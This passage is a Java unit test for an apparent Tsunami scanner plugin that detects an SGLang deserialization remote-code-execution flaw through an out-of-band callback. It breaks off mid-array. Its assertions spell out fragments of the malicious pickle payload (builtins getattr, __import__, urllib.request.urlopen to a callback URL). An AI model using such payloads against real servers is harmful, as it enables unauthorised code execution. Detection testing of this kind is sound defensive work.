/*
 * Copyright 2026 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 * http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */
package com.google.tsunami.plugins.detectors.rce.sglang.cve202686793;

import static com.google.common.truth.Truth.assertThat;
import static com.google.common.truth.extensions.proto.ProtoTruth.assertThat;
import static com.google.tsunami.common.data.NetworkEndpointUtils.forIp;
import static com.google.tsunami.common.data.NetworkEndpointUtils.forIpAndPort;
import static java.nio.charset.StandardCharsets.ISO_8859_1;
import static java.nio.charset.StandardCharsets.UTF_8;

import com.google.common.collect.ImmutableList;
import com.google.common.util.concurrent.ListenableFuture;
import com.google.gson.JsonArray;
import com.google.gson.JsonObject;
import com.google.gson.JsonParser;
import com.google.inject.Guice;
import com.google.inject.Injector;
import com.google.protobuf.ByteString;
import com.google.protobuf.util.Timestamps;
import com.google.tsunami.common.net.http.HttpClient;
import com.google.tsunami.common.net.http.HttpClientModule;
import com.google.tsunami.common.net.http.HttpHeaders;
import com.google.tsunami.common.net.http.HttpRequest;
import com.google.tsunami.common.net.http.HttpResponse;
import com.google.tsunami.common.net.http.HttpStatus;
import com.google.tsunami.common.time.testing.FakeUtcClock;
import com.google.tsunami.common.time.testing.FakeUtcClockModule;
import com.google.tsunami.plugin.TcsClient;
import com.google.tsunami.plugin.payload.PayloadSecretGenerator;
import com.google.tsunami.plugin.payload.testing.FakePayloadGeneratorModule;
import com.google.tsunami.proto.AdditionalDetail;
import com.google.tsunami.proto.DetectionReport;
import com.google.tsunami.proto.DetectionReportList;
import com.google.tsunami.proto.DetectionStatus;
import com.google.tsunami.proto.NetworkService;
import com.google.tsunami.proto.Severity;
import com.google.tsunami.proto.TargetInfo;
import com.google.tsunami.proto.TextData;
import com.google.tsunami.proto.TransportProtocol;
import com.google.tsunami.proto.Vulnerability;
import com.google.tsunami.proto.VulnerabilityId;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InterruptedIOException;
import java.net.InetAddress;
import java.net.SocketTimeoutException;
import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.time.Duration;
import java.time.Instant;
import java.util.Base64;
import java.util.Objects;
import java.util.OptionalInt;
import java.util.concurrent.CopyOnWriteArrayList;
import okhttp3.mockwebserver.Dispatcher;
import okhttp3.mockwebserver.MockResponse;
import okhttp3.mockwebserver.MockWebServer;
import okhttp3.mockwebserver.QueueDispatcher;
import okhttp3.mockwebserver.RecordedRequest;
import okhttp3.mockwebserver.SocketPolicy;
import org.junit.After;
import org.junit.Before;
import org.junit.Test;
import org.junit.runner.RunWith;
import org.junit.runners.JUnit4;

/** Unit tests for {@link SglangCve202686793Detector}. */
@RunWith(JUnit4.class)
public final class SglangCve202686793DetectorTest {

  private static final int MAX_INFO_RESPONSE_BYTES = 256 * 1024;

  private final FakeUtcClock fakeUtcClock =
      FakeUtcClock.create().setNow(Instant.parse("2026-01-01T00:00:00.00Z"));

  private MockWebServer mockWebServer;
  private MockWebServer mockCallbackServer;

  @Before
  public void setUp() throws IOException {
    InetAddress loopback = InetAddress.getByAddress(new byte[] {127, 0, 0, 1});
    QueueDispatcher webDispatcher = new QueueDispatcher();
    webDispatcher.setFailFast(true);
    mockWebServer = new MockWebServer();
    mockWebServer.setDispatcher(webDispatcher);
    mockWebServer.start(loopback, 0);

    QueueDispatcher callbackDispatcher = new QueueDispatcher();
    callbackDispatcher.setFailFast(true);
    mockCallbackServer = new MockWebServer();
    mockCallbackServer.setDispatcher(callbackDispatcher);
    mockCallbackServer.start(loopback, 0);
  }

  @After
  public void tearDown() throws IOException {
    var unused = Thread.interrupted();
    mockWebServer.shutdown();
    mockCallbackServer.shutdown();
  }

  private Injector createInjector(boolean callbackServerEnabled) {
    FakePayloadGeneratorModule.Builder payloadBuilder = FakePayloadGeneratorModule.builder();
    if (callbackServerEnabled) {
      payloadBuilder.setCallbackServer(mockCallbackServer);
    }
    return Guice.createInjector(
        new FakeUtcClockModule(fakeUtcClock),
        new HttpClientModule.Builder().build(),
        payloadBuilder.build(),
        new SglangCve202686793DetectorBootstrapModule());
  }

  private SglangCve202686793Detector createDetector(boolean callbackServerEnabled) {
    return createInjector(callbackServerEnabled).getInstance(SglangCve202686793Detector.class);
  }

  private SglangCve202686793Detector createDetectorWithInterceptor(RequestInterceptor interceptor) {
    Injector injector = createInjector(true);
    HttpClient delegateClient = injector.getInstance(HttpClient.class);
    return new SglangCve202686793Detector(
        fakeUtcClock,
        new InterceptingHttpClient(delegateClient, interceptor),
        injector.getInstance(TcsClient.class),
        injector.getInstance(PayloadSecretGenerator.class));
  }

  private TargetInfo createTargetInfo() {
    return TargetInfo.newBuilder().addNetworkEndpoints(forIp("127.0.0.1")).build();
  }

  private NetworkService createWebService() {
    return NetworkService.newBuilder()
        .setNetworkEndpoint(forIpAndPort("127.0.0.1", mockWebServer.getPort()))
        .setTransportProtocol(TransportProtocol.TCP)
        .setServiceName("http")
        .build();
  }

  private String baseUrl() {
    return "http://127.0.0.1:" + mockWebServer.getPort();
  }

  @Test
  public void getAdvisories_returnsExpectedAdvisory() {
    SglangCve202686793Detector detector = createDetector(false);

    assertThat(detector.getAdvisories())
        .containsExactly(
            Vulnerability.newBuilder()
                .setMainId(
                    VulnerabilityId.newBuilder()
                        .setPublisher("GOOGLE")
                        .setValue("SGLANG_UPDATE_WEIGHTS_FROM_TENSOR_RCE"))
                .addRelatedId(
                    VulnerabilityId.newBuilder().setPublisher("CVE").setValue("CVE-2026-86793"))
                .addRelatedId(
                    VulnerabilityId.newBuilder().setPublisher("CVE").setValue("CVE-2025-10164"))
                .setSeverity(Severity.CRITICAL)
                .setTitle(SglangCve202686793Detector.VULNERABILITY_REPORT_TITLE)
                .setDescription(SglangCve202686793Detector.VULN_DESCRIPTION)
                .setRecommendation(SglangCve202686793Detector.RECOMMENDATION)
                .build());
  }

  @Test
  public void detect_whenCallbackServerDisabled_skipsWithoutSendingRequests() {
    SglangCve202686793Detector detector = createDetector(false);

    DetectionReportList reports =
        detector.detect(createTargetInfo(), ImmutableList.of(createWebService()));

    assertThat(reports.getDetectionReportsList()).isEmpty();
    assertThat(mockWebServer.getRequestCount()).isEqualTo(0);
    assertThat(mockCallbackServer.getRequestCount()).isEqualTo(0);
  }

  @Test
  public void detect_whenNonWebService_skipsWithoutSendingRequests() {
    SglangCve202686793Detector detector = createDetector(true);
    NetworkService sshService =
        NetworkService.newBuilder()
            .setNetworkEndpoint(forIpAndPort("127.0.0.1", mockWebServer.getPort()))
            .setTransportProtocol(TransportProtocol.TCP)
            .setServiceName("ssh")
            .build();

    DetectionReportList reports = detector.detect(createTargetInfo(), ImmutableList.of(sshService));

    assertThat(reports.getDetectionReportsList()).isEmpty();
    assertThat(mockWebServer.getRequestCount()).isEqualTo(0);
    assertThat(mockCallbackServer.getRequestCount()).isEqualTo(0);
  }

  @Test
  public void detect_whenVulnerableSglang_reportsVulnerabilityVerified() {
    CopyOnWriteArrayList<String> postBodies = new CopyOnWriteArrayList<>();
    mockWebServer.setDispatcher(
        new Dispatcher() {
          @Override
          public MockResponse dispatch(RecordedRequest request) {
            String path = request.getPath();
            if (path == null) {
              return new MockResponse().setResponseCode(404);
            }
            return switch (path) {
              case "/model_info" ->
                  new MockResponse()
                      .setResponseCode(200)
                      .setBody(
                          "{\"model_path\":\"/models/llama\",\"tokenizer_path\":\"/models/llama\"}");
              case "/server_info" ->
                  new MockResponse()
                      .setResponseCode(200)
                      .setBody("{\"tp_size\":2,\"version\":\"0.5.20\"}");
              case "/update_weights_from_tensor" -> {
                postBodies.add(request.getBody().readUtf8());
                yield new MockResponse()
                    .setResponseCode(200)
                    .setBody("{\"success\":true,\"message\":\"Success\"}");
              }
              default -> new MockResponse().setResponseCode(404);
            };
          }
        });
    mockCallbackServer.enqueue(
        new MockResponse().setResponseCode(200).setBody("{\"hasHttpInteraction\":true}"));

    SglangCve202686793Detector detector = createDetector(true);
    TargetInfo target = createTargetInfo();
    NetworkService service = createWebService();

    DetectionReportList reports = detector.detect(target, ImmutableList.of(service));

    assertThat(postBodies).hasSize(1);
    JsonObject parsed = JsonParser.parseString(postBodies.get(0)).getAsJsonObject();
    assertThat(parsed.get("load_format").getAsString()).isEqualTo("direct");
    assertThat(parsed.get("flush_cache").getAsBoolean()).isFalse();
    JsonArray tensors = parsed.getAsJsonArray("serialized_named_tensors");
    assertThat(tensors.size()).isEqualTo(2);
    byte[] rank0Frame = Base64.getDecoder().decode(tensors.get(0).getAsString());
    String rank0Ascii = new String(rank0Frame, ISO_8859_1);
    assertThat(rank0Ascii).contains("cbuiltins\ngetattr\n");
    assertThat(rank0Ascii).contains("cbuiltins\n__import__\n");
    assertThat(rank0Ascii).contains("urllib.request.urlopen(_u,None,3.0)");
    assertThat(rank0Ascii).contains("except Exception:");
    assertThat(rank0Ascii)
        .contains(
            "http://" + mockCallbackServer.getHostName() + ":" + mockCallbackServer.getPort());
    byte[] rank1Frame = Base64.getDecoder().decode(tensors.get(1).getAsString());
    assertThat(rank1Frame).isEqualTo(SglangCve202686793Detector.buildEmptyListPickleFrame());
    assertThat(mockCallbackServer.getRequestCount()).isEqualTo(1);
    assertThat(reports.getDetectionReportsList())
        .containsExactly(
            DetectionReport.newBuilder()
                .setTargetInfo(target)
                .setNetworkService(service)
                .setDetectionTimestamp(Timestamps.fromMillis(fakeUtcClock.instant().toEpochMilli()))
                .setDetectionStatus(DetectionStatus.VULNERABILITY_VERIFIED)
                .setVulnerability(
                    detector.getAdvisories().get(0).toBuilder()
                        .addAdditionalDetails(
                            AdditionalDetail.newBuilder()
                                .setDescription(
                                    "SGLang /update_weights_from_tensor out-of-band callback"
                                        + " verification")
                                .setTextData(
                                    TextData.newBuilder()
                                        .setText(
                                            "Verified unauthenticated SGLang deserialization RCE"
                                                + " at "
                                                + baseUrl()
                                                + "/update_weights_from_tensor"
                                                + " (model_path=\"/models/llama\", tp_size=2) via"
                                                + " out-of-band HTTP callback.")))
                        .build())
                .build());
  }

  @Test
  public void detect_whenLegacyGetModelInfoAndGetServerInfo_reportsVulnerability() {
    CopyOnWriteArrayList<String> postBodies = new CopyOnWriteArrayList<>();
    mockWebServer.setDispatcher(
        new Dispatcher() {
          @Override
          public MockResponse dispatch(RecordedRequest request) {
            String path = request.getPath();
            if (path == null) {
              return new MockResponse().setResponseCode(404);
            }
            return switch (path) {
              case "/model_info" -> new MockResponse().setResponseCode(404);
              case "/server_info" -> new MockResponse().setResponseCode(405);
              case "/get_model_info" ->
                  new MockResponse()
                      .setResponseCode(200)
                      .setBody("{\"model_path\":\"/tiny\",\"tokenizer_path\":\"/tiny\"}");
              case "/get_server_info" ->
                  new MockResponse().setResponseCode(200).setBody("{\"tp_size\":1}");
              case "/update_weights_from_tensor" -> {
                postBodies.add(request.getBody().readUtf8());
                yield new MockResponse().setResponseCode(200).setBody("{\"success\":true}");
              }
              default -> new MockResponse().setResponseCode(404);
            };
          }
        });
    mockCallbackServer.enqueue(
        new MockResponse().setResponseCode(200).setBody("{\"hasDnsInteraction\":true}"));

    SglangCve202686793Detector detector = createDetector(true);
    DetectionReportList reports =
        detector.detect(createTargetInfo(), ImmutableList.of(createWebService()));

    assertThat(postBodies).hasSize(1);
    JsonObject parsed = JsonParser.parseString(postBodies.get(0)).getAsJsonObject();
    JsonArray tensors = parsed.getAsJsonArray("serialized_named_tensors");
    assertThat(tensors.size()).isEqualTo(1);
    assertThat(mockWebServer.getRequestCount()).isEqualTo(5);
    assertThat(mockCallbackServer.getRequestCount()).isEqualTo(1);
    assertThat(reports.getDetectionReportsList()).hasSize(1);
  }

  @Test
  public void detect_whenServerInfo404FallsBackToGetServerInfo_reportsVulnerability() {
    CopyOnWriteArrayList<String> postBodies = new CopyOnWriteArrayList<>();
    mockWebServer.setDispatcher(
        new Dispatcher() {
          @Override
          public MockResponse dispatch(RecordedRequest request) {
            String path = request.getPath();
            if (path == null) {
              return new MockResponse().setResponseCode(404);
            }
            return switch (path) {
              case "/model_info" ->
                  new MockResponse()
                      .setResponseCode(200)
                      .setBody("{\"model_path\":\"/tiny\",\"tokenizer_path\":\"/tiny\"}");
              case "/server_info" -> new MockResponse().setResponseCode(404);
              case "/get_server_info" ->
                  new MockResponse().setResponseCode(200).setBody("{\"tp_size\":4}");
              case "/update_weights_from_tensor" -> {
                postBodies.add(request.getBody().readUtf8());
                yield new MockResponse().setResponseCode(200).setBody("{\"success\":true}");
              }
              default -> new MockResponse().setResponseCode(404);
            };
          }
        });
    mockCallbackServer.enqueue(
        new MockResponse().setResponseCode(200).setBody("{\"hasHttpInteraction\":true}"));

    SglangCve202686793Detector detector = createDetector(true);
    DetectionReportList reports =
        detector.detect(createTargetInfo(), ImmutableList.of(createWebService()));

    assertThat(postBodies).hasSize(1);
    JsonObject parsed = JsonParser.parseString(postBodies.get(0)).getAsJsonObject();
    JsonArray tensors = parsed.getAsJsonArray("serialized_named_tensors");
    assertThat(tensors.size()).isEqualTo(4);
    byte[] rank0 = Base64.getDecoder().decode(tensors.get(0).getAsString());
    assertThat(new String(rank0, ISO_8859_1)).contains("urllib.request.urlopen(_u,None,3.0)");
    byte[] expectedEmpty = SglangCve202686793Detector.buildEmptyListPickleFrame();
    for (int i = 1; i < 4; i++) {
      assertThat(Base64.getDecoder().decode(tensors.get(i).getAsString())).isEqualTo(expectedEmpty);
    }
    assertThat(mockWebServer.getRequestCount()).isEqualTo(4);
    assertThat(mockCallbackServer.getRequestCount()).isEqualTo(1);
    assertThat(reports.getDetectionReportsList()).hasSize(1);
  }

  @Test
  public void detect_whenServerInfoEndpointsMissing_skipsWithoutPost() {
    mockWebServer.enqueue(
        new MockResponse()
            .setResponseCode(200)
            .setBody("{\"model_path\":\"/tiny\",\"tokenizer_path\":\"/tiny\"}"));
    mockWebServer.enqueue(new MockResponse().setResponseCode(404));
    mockWebServer.enqueue(new MockResponse().setResponseCode(404));

    SglangCve202686793Detector detector = createDetector(true);
    DetectionReportList reports =
        detector.detect(createTargetInfo(), ImmutableList.of(createWebService()));

    assertThat(reports.getDetectionReportsList()).isEmpty();
    assertThat(mockWebServer.getRequestCount()).isEqualTo(3);
    assertThat(mockCallbackServer.getRequestCount()).isEqualTo(0);
  }

  @Test
  public void detect_whenServerInfoReturns500_skipsWithoutFallbackOrPost() {
    mockWebServer.enqueue(
        new MockResponse()
            .setResponseCode(200)
            .setBody("{\"model_path\":\"/tiny\",\"tokenizer_path\":\"/tiny\"}"));
    mockWebServer.enqueue(new MockResponse().setResponseCode(500));

    SglangCve202686793Detector detector = createDetector(true);
    DetectionReportList reports =
        detector.detect(createTargetInfo(), ImmutableList.of(createWebService()));

    assertThat(reports.getDetectionReportsList()).isEmpty();
    assertThat(mockWebServer.getRequestCount()).isEqualTo(2);
    assertThat(mockCallbackServer.getRequestCount()).isEqualTo(0);
  }

  @Test
  public void detect_whenPatchedSglangReturns400AndNoCallback_returnsEmpty() {
    mockWebServer.setDispatcher(
        new Dispatcher() {
          @Override
          public MockResponse dispatch(RecordedRequest request) {
            String path = request.getPath();
            if (path == null) {
              return new MockResponse().setResponseCode(404);
            }
            return switch (path) {
              case "/model_info" ->
                  new MockResponse()
                      .setResponseCode(200)
                      .setBody("{\"model_path\":\"/tiny\",\"tokenizer_path\":\"/tiny\"}");
              case "/server_info" ->
                  new MockResponse().setResponseCode(200).setBody("{\"tp_size\":1}");
              case "/update_weights_from_tensor" ->
                  new MockResponse()
                      .setResponseCode(400)
                      .setBody(
                          "{\"success\":false,\"message\":\"update_weights_from_tensor must run"
                              + " between begin_weight_update() and end_weight_update()\"}");
              default -> new MockResponse().setResponseCode(404);
            };
          }
        });
    mockCallbackServer.enqueue(new MockResponse().setResponseCode(404));

    SglangCve202686793Detector detector = createDetector(true);
    DetectionReportList reports =
        detector.detect(createTargetInfo(), ImmutableList.of(createWebService()));

    assertThat(reports.getDetectionReportsList()).isEmpty();
    assertThat(mockWebServer.getRequestCount()).isEqualTo(3);
    assertThat(mockCallbackServer.getRequestCount()).isEqualTo(1);
  }

  @Test
  public void detect_whenProtectedOrNonSglang_shortCircuitsWithoutSendingPicklePost() {
    mockWebServer.setDispatcher(
        new Dispatcher() {
          @Override
          public MockResponse dispatch(RecordedRequest request) {
            if (Objects.equals(request.getPath(), "/model_info")) {
              return new MockResponse()
                  .setResponseCode(401)
                  .setBody("{\"detail\":\"Unauthorized\"}");
            }
            return new MockResponse().setResponseCode(500);
          }
        });

    SglangCve202686793Detector detector = createDetector(true);
    DetectionReportList reports =
        detector.detect(createTargetInfo(), ImmutableList.of(createWebService()));

    assertThat(reports.getDetectionReportsList()).isEmpty();
    assertThat(mockWebServer.getRequestCount()).isEqualTo(1);
    assertThat(mockCallbackServer.getRequestCount()).isEqualTo(0);
  }

  @Test
  public void detect_whenNonSglang200Html_shortCircuitsWithoutSendingPicklePost() {
    mockWebServer.enqueue(new MockResponse().setResponseCode(200).setBody("<html>hello</html>"));

    SglangCve202686793Detector detector = createDetector(true);
    DetectionReportList reports =
        detector.detect(createTargetInfo(), ImmutableList.of(createWebService()));

    assertThat(reports.getDetectionReportsList()).isEmpty();
    assertThat(mockWebServer.getRequestCount()).isEqualTo(1);
    assertThat(mockCallbackServer.getRequestCount()).isEqualTo(0);
  }

  @Test
  public void detect_whenMissingFieldsInModelInfo_shortCircuits() {
    for (String body :
        new String[] {
          "",
          "[]",
          "{\"model_path\":\"/m\"}",
          "{\"model_path\":\"\",\"tokenizer_path\":\"/t\"}",
          "{\"model_path\":\"/m\",\"tokenizer_path\":123}"
        }) {
      mockWebServer.enqueue(new MockResponse().setResponseCode(200).setBody(body));
    }

    SglangCve202686793Detector detector = createDetector(true);
    for (int i = 0; i < 5; i++) {
      DetectionReportList reports =
          detector.detect(createTargetInfo(), ImmutableList.of(createWebService()));
      assertThat(reports.getDetectionReportsList()).isEmpty();
    }

    assertThat(mockWebServer.getRequestCount()).isEqualTo(5);
    assertThat(mockCallbackServer.getRequestCount()).isEqualTo(0);
  }

  @Test
  public void detect_whenModelInfo405AndGetModelInfo404_skipsWithoutPost() {
    mockWebServer.enqueue(new MockResponse().setResponseCode(405));
    mockWebServer.enqueue(new MockResponse().setResponseCode(404));

    SglangCve202686793Detector detector = createDetector(true);
    DetectionReportList reports =
        detector.detect(createTargetInfo(), ImmutableList.of(createWebService()));

    assertThat(reports.getDetectionReportsList()).isEmpty();
    assertThat(mockWebServer.getRequestCount()).isEqualTo(2);
    assertThat(mockCallbackServer.getRequestCount()).isEqualTo(0);
  }

  @Test
  public void detect_whenModelInfoRedirects_doesNotFollowRedirect() {
    mockWebServer.enqueue(
        new MockResponse().setResponseCode(302).addHeader("Location", "/redirect_model_info"));

    SglangCve202686793Detector detector = createDetector(true);
    DetectionReportList reports =
        detector.detect(createTargetInfo(), ImmutableList.of(createWebService()));

    assertThat(reports.getDetectionReportsList()).isEmpty();
    assertThat(mockWebServer.getRequestCount()).isEqualTo(1);
    assertThat(mockCallbackServer.getRequestCount()).isEqualTo(0);
  }

  @Test
  public void detect_whenPostDisconnects_skipsCallbackPolling() {
    mockWebServer.enqueue(
        new MockResponse()
            .setResponseCode(200)
            .setBody("{\"model_path\":\"/tiny\",\"tokenizer_path\":\"/tiny\"}"));
    mockWebServer.enqueue(new MockResponse().setResponseCode(200).setBody("{\"tp_size\":1}"));
    mockWebServer.enqueue(new MockResponse().setSocketPolicy(SocketPolicy.DISCONNECT_AT_START));

    SglangCve202686793Detector detector = createDetector(true);
    DetectionReportList reports =
        detector.detect(createTargetInfo(), ImmutableList.of(createWebService()));

    assertThat(reports.getDetectionReportsList()).isEmpty();
    assertThat(mockWebServer.getRequestCount()).isEqualTo(3);
    assertThat(mockCallbackServer.getRequestCount()).isEqualTo(0);
  }

  @Test
  public void detect_whenPreflightNetworkFailure_returnsEmpty() throws IOException {
    NetworkService closedSvc = createWebService();
    mockWebServer.shutdown();

    SglangCve202686793Detector detector = createDetector(true);
    DetectionReportList reports = detector.detect(createTargetInfo(), ImmutableList.of(closedSvc));

    assertThat(reports.getDetectionReportsList()).isEmpty();
    assertThat(mockCallbackServer.getRequestCount()).isEqualTo(0);
  }

  @Test
  public void detect_whenPostTimesOutWithMatchingCallback_reportsVulnerability() {
    mockWebServer.enqueue(
        new MockResponse()
            .setResponseCode(200)
            .setBody("{\"model_path\":\"/tiny\",\"tokenizer_path\":\"/tiny\"}"));
    mockWebServer.enqueue(new MockResponse().setResponseCode(200).setBody("{\"tp_size\":1}"));
    mockCallbackServer.enqueue(
        new MockResponse().setResponseCode(200).setBody("{\"hasHttpInteraction\":true}"));

    CopyOnWriteArrayList<String> timedOutBodies = new CopyOnWriteArrayList<>();
    SglangCve202686793Detector detector =
        createDetectorWithInterceptor((request, service, delegate) -> {
          if (request.url().endsWith("/update_weights_from_tensor")) {
            timedOutBodies.add(request.requestBody().orElse(ByteString.EMPTY).toStringUtf8());
            throw new SocketTimeoutException("Simulated POST read timeout");
          }
          return delegate.send(request, service);
        });

    DetectionReportList reports =
        detector.detect(createTargetInfo(), ImmutableList.of(createWebService()));

    assertThat(Thread.currentThread().isInterrupted()).isFalse();
    assertThat(timedOutBodies).hasSize(1);
    assertThat(mockWebServer.getRequestCount()).isEqualTo(2);
    assertThat(mockCallbackServer.getRequestCount()).isEqualTo(1);
    assertThat(reports.getDetectionReportsList()).hasSize(1);
    assertThat(reports.getDetectionReports(0).getDetectionStatus())
        .isEqualTo(DetectionStatus.VULNERABILITY_VERIFIED);
  }

  @Test
  public void detect_whenPostHitsCallTimeoutInterruptedIo_pollsCallbackAndScansRemainingServices() {
    mockWebServer.enqueue(
        new MockResponse()
            .setResponseCode(200)
            .setBody("{\"model_path\":\"/tiny1\",\"tokenizer_path\":\"/tiny1\"}"));
    mockWebServer.enqueue(new MockResponse().setResponseCode(200).setBody("{\"tp_size\":1}"));
    mockWebServer.enqueue(
        new MockResponse()
            .setResponseCode(200)
            .setBody("{\"model_path\":\"/tiny2\",\"tokenizer_path\":\"/tiny2\"}"));
    mockWebServer.enqueue(new MockResponse().setResponseCode(200).setBody("{\"tp_size\":1}"));
    mockCallbackServer.enqueue(
        new MockResponse().setResponseCode(200).setBody("{\"hasHttpInteraction\":true}"));
    mockCallbackServer.enqueue(
        new MockResponse().setResponseCode(200).setBody("{\"hasHttpInteraction\":true}"));

    CopyOnWriteArrayList<String> timedOutBodies = new CopyOnWriteArrayList<>();
    SglangCve202686793Detector detector =
        createDetectorWithInterceptor((request, service, delegate) -> {
          if (request.url().endsWith("/update_weights_from_tensor")) {
            int attempt = timedOutBodies.size();
            timedOutBodies.add(request.requestBody().orElse(ByteString.EMPTY).toStringUtf8());
            // OkHttp RealCall.timeoutExit() throws InterruptedIOException("timeout") and Okio
            // Timeout.throwIfReached() throws InterruptedIOException("deadline reached") when
            // callTimeout expires without thread interruption.
            throw new InterruptedIOException(attempt == 0 ? "timeout" : "deadline reached");
          }
          return delegate.send(request, service);
        });

    NetworkService service1 = createWebService();
    NetworkService service2 = createWebService().toBuilder().setServiceName("http-alt").build();
    DetectionReportList reports =
        detector.detect(createTargetInfo(), ImmutableList.of(service1, service2));

    assertThat(Thread.currentThread().isInterrupted()).isFalse();
    assertThat(timedOutBodies).hasSize(2);
    assertThat(mockWebServer.getRequestCount()).isEqualTo(4);
    assertThat(mockCallbackServer.getRequestCount()).isEqualTo(2);
    assertThat(reports.getDetectionReportsList()).hasSize(2);
    assertThat(reports.getDetectionReports(0).getDetectionStatus())
        .isEqualTo(DetectionStatus.VULNERABILITY_VERIFIED);
    assertThat(
            reports
                .getDetectionReports(0)
                .getVulnerability()
                .getAdditionalDetails(0)
                .getTextData()
                .getText())
        .contains("model_path=\"/tiny1\"");
    assertThat(reports.getDetectionReports(1).getDetectionStatus())
        .isEqualTo(DetectionStatus.VULNERABILITY_VERIFIED);
    assertThat(
            reports
                .getDetectionReports(1)
                .getVulnerability()
                .getAdditionalDetails(0)
                .getTextData()
                .getText())
        .contains("model_path=\"/tiny2\"");
  }

  @Test
  public void detect_whenPostInterrupted_returnsEmptyWithoutPollingCallback() {
    mockWebServer.enqueue(
        new MockResponse()
            .setResponseCode(200)
            .setBody("{\"model_path\":\"/tiny\",\"tokenizer_path\":\"/tiny\"}"));
    mockWebServer.enqueue(new MockResponse().setResponseCode(200).setBody("{\"tp_size\":1}"));
    mockCallbackServer.enqueue(
        new MockResponse().setResponseCode(200).setBody("{\"hasHttpInteraction\":true}"));

    SglangCve202686793Detector detector =
        createDetectorWithInterceptor((request, service, delegate) -> {
          if (request.url().endsWith("/update_weights_from_tensor")) {
            // Simulate Okio Timeout.throwIfReached() clearing the thread's interrupt flag
            // before throwing InterruptedIOException("thread interrupted").
            Thread.currentThread().interrupt();
            var unused = Thread.interrupted();
            throw new InterruptedIOException("thread interrupted");
          }
          return delegate.send(request, service);
        });

    NetworkService service = createWebService();
    try {
      DetectionReportList reports =
          detector.detect(createTargetInfo(), ImmutableList.of(service, service));

      assertThat(reports.getDetectionReportsList()).isEmpty();
      assertThat(mockWebServer.getRequestCount()).isEqualTo(2);
      assertThat(mockCallbackServer.getRequestCount()).isEqualTo(0);
      assertThat(Thread.currentThread().isInterrupted()).isTrue();
    } finally {
      var unused = Thread.interrupted();
    }
  }

  @Test
  public void detect_whenPostInterruptedWithShortMessage_returnsEmptyWithoutPollingCallback() {
    mockWebServer.enqueue(
        new MockResponse()
            .setResponseCode(200)
            .setBody("{\"model_path\":\"/tiny\",\"tokenizer_path\":\"/tiny\"}"));
    mockWebServer.enqueue(new MockResponse().setResponseCode(200).setBody("{\"tp_size\":1}"));
    mockCallbackServer.enqueue(
        new MockResponse().setResponseCode(200).setBody("{\"hasHttpInteraction\":true}"));

    SglangCve202686793Detector detector =
        createDetectorWithInterceptor((request, service, delegate) -> {
          if (request.url().endsWith("/update_weights_from_tensor")) {
            var unused = Thread.interrupted();
            throw new InterruptedIOException("interrupted");
          }
          return delegate.send(request, service);
        });

    NetworkService service = createWebService();
    try {
      DetectionReportList reports =
          detector.detect(createTargetInfo(), ImmutableList.of(service, service));

      assertThat(reports.getDetectionReportsList()).isEmpty();
      assertThat(mockWebServer.getRequestCount()).isEqualTo(2);
      assertThat(mockCallbackServer.getRequestCount()).isEqualTo(0);
      assertThat(Thread.currentThread().isInterrupted()).isTrue();
    } finally {
      var unused = Thread.interrupted();
    }
  }

  @Test
  public void detect_whenPostThrowsInterruptedIoWhileThreadInterrupted_skipsCallbackPolling() {
    mockWebServer.enqueue(
        new MockResponse()
            .setResponseCode(200)
            .setBody("{\"model_path\":\"/tiny\",\"tokenizer_path\":\"/tiny\"}"));
    mockWebServer.enqueue(new MockResponse().setResponseCode(200).setBody("{\"tp_size\":1}"));
    mockCallbackServer.enqueue(
        new MockResponse().setResponseCode(200).setBody("{\"hasHttpInteraction\":true}"));

    SglangCve202686793Detector detector =
        createDetectorWithInterceptor((request, service, delegate) -> {
          if (request.url().endsWith("/update_weights_from_tensor")) {
            Thread.currentThread().interrupt();
            throw new InterruptedIOException("timeout");
          }
          return delegate.send(request, service);
        });

    NetworkService service = createWebService();
    try {
      DetectionReportList reports =
          detector.detect(createTargetInfo(), ImmutableList.of(service, service));

      assertThat(reports.getDetectionReportsList()).isEmpty();
      assertThat(mockWebServer.getRequestCount()).isEqualTo(2);
      assertThat(mockCallbackServer.getRequestCount()).isEqualTo(0);
      assertThat(Thread.currentThread().isInterrupted()).isTrue();
    } finally {
      var unused = Thread.interrupted();
    }
  }

  @Test
  public void detect_whenInterruptedAtEntryOrBetweenProbes_cancelsWithoutSendingNextRequest() {
    SglangCve202686793Detector detector = createDetector(true);
    Thread.currentThread().interrupt();
    try {
      DetectionReportList reports =
          detector.detect(createTargetInfo(), ImmutableList.of(createWebService()));
      assertThat(reports.getDetectionReportsList()).isEmpty();
      assertThat(mockWebServer.getRequestCount()).isEqualTo(0);
      assertThat(mockCallbackServer.getRequestCount()).isEqualTo(0);
      assertThat(Thread.currentThread().isInterrupted()).isTrue();
    } finally {
      var unused = Thread.interrupted();
    }

    mockWebServer.enqueue(
        new MockResponse()
            .setResponseCode(200)
            .setBody("{\"model_path\":\"/tiny\",\"tokenizer_path\":\"/tiny\"}"));
    SglangCve202686793Detector midProbeInterruptedDetector =
        createDetectorWithInterceptor((request, service, delegate) -> {
          HttpResponse resp = delegate.send(request, service);
          if (request.url().endsWith("/model_info")) {
            Thread.currentThread().interrupt();
          }
          return resp;
        });

    try {
      DetectionReportList reports =
          midProbeInterruptedDetector.detect(
              createTargetInfo(), ImmutableList.of(createWebService()));
      assertThat(reports.getDetectionReportsList()).isEmpty();
      assertThat(mockWebServer.getRequestCount()).isEqualTo(1);
      assertThat(mockCallbackServer.getRequestCount()).isEqualTo(0);
      assertThat(Thread.currentThread().isInterrupted()).isTrue();
    } finally {
      var unused = Thread.interrupted();
    }
  }

  @Test
  public void isKnownPatchedVersion_classifiesReleasesAndPrereleasesConservatively() {
    for (String patched :
        new String[] {
          "0.5.21",
          "v0.5.21",
          " v0.5.21 ",
          "0.5.21.post1",
          "0.5.21+cu124",
          "0.5.22",
          "0.6.0",
          "1.0.0"
        }) {
      assertThat(SglangCve202686793Detector.isKnownPatchedVersion(patched)).isTrue();
    }

    for (String shouldProbe :
        new String[] {
          "0.5.20",
          "v0.5.20",
          "0.5.3",
          "0.4.99",
          "0.5.21rc0",
          "0.5.21.dev0",
          "0.5.21-rc1",
          "0.5.21a1",
          "dev",
          "",
